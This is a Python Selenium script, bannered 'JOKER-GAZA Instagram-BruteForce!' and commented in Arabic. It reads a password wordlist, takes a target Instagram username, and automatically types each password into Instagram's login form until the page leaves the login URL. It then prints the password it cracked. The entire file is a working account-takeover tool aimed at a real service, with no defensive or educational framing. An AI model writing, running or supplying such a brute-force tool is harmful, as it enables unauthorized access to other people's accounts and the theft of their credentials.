from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.common.keys import Keys
import time

joker = '''
     ███████╗ ██████╗ ██╗  ██╗███████╗██████╗
     ██╔════╝██╔═══██╗██║ ██╔╝██╔════╝██╔══██╗
     █████╗  ██║   ██║█████╔╝ █████╗  ██████╔╝
     ██╔══╝  ██║   ██║██╔═██╗ ██╔══╝  ██╔══██╗
     ██║     ╚██████╔╝██║  ██╗███████╗██║  ██║
     ╚═╝      ╚═════╝ ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝
                JOKER-GAZA
          Instagram-BruteForce!
'''
print(joker)

wordlist_name = input("Enter wordlist file name (without .txt): ")
adminusername = input("Enter Instagram username: ")

try:
    with open(f"{wordlist_name}.txt", "r") as f:
        wordlist = [line.strip() for line in f.readlines()]
except FileNotFoundError:
    print("Error: Wordlist file not found!")
    exit()

# تشغيل المتصفح مرة واحدة فقط خارج الحلقة
browser = webdriver.Chrome() 
browser.get("https://www.instagram.com/")
time.sleep(3) # انتظار تحميل الصفحة

key = None
for i, sifre in enumerate(wordlist, 1):
    try:
        # إيجاد الحقول وإدخال البيانات
        username_field = browser.find_element(By.NAME, "username")
        password_field = browser.find_element(By.NAME, "password")

        # مسح الحقول قبل الكتابة
        username_field.send_keys(Keys.CONTROL + "a")
        username_field.send_keys(Keys.DELETE)
        password_field.send_keys(Keys.CONTROL + "a")
        password_field.send_keys(Keys.DELETE)

        username_field.send_keys(adminusername)
        password_field.send_keys(sifre)
        password_field.send_keys(Keys.ENTER)

        print(f"Attempt {i}: Testing password -> {sifre}")
        time.sleep(5) # انتظار استجابة الموقع

        # التحقق مما إذا كان تسجيل الدخول نجح (البحث عن عنصر لا يظهر إلا بعد الدخول)
        if "login" not in browser.current_url:
            print(f"✅ Success! Password is: {sifre}")
            key = sifre
            break
            
    except Exception as e:
        print(f"Error during attempt {i}: {e}")
        continue

if not key:
    print("Failed to find the password.")
    browser.quit()
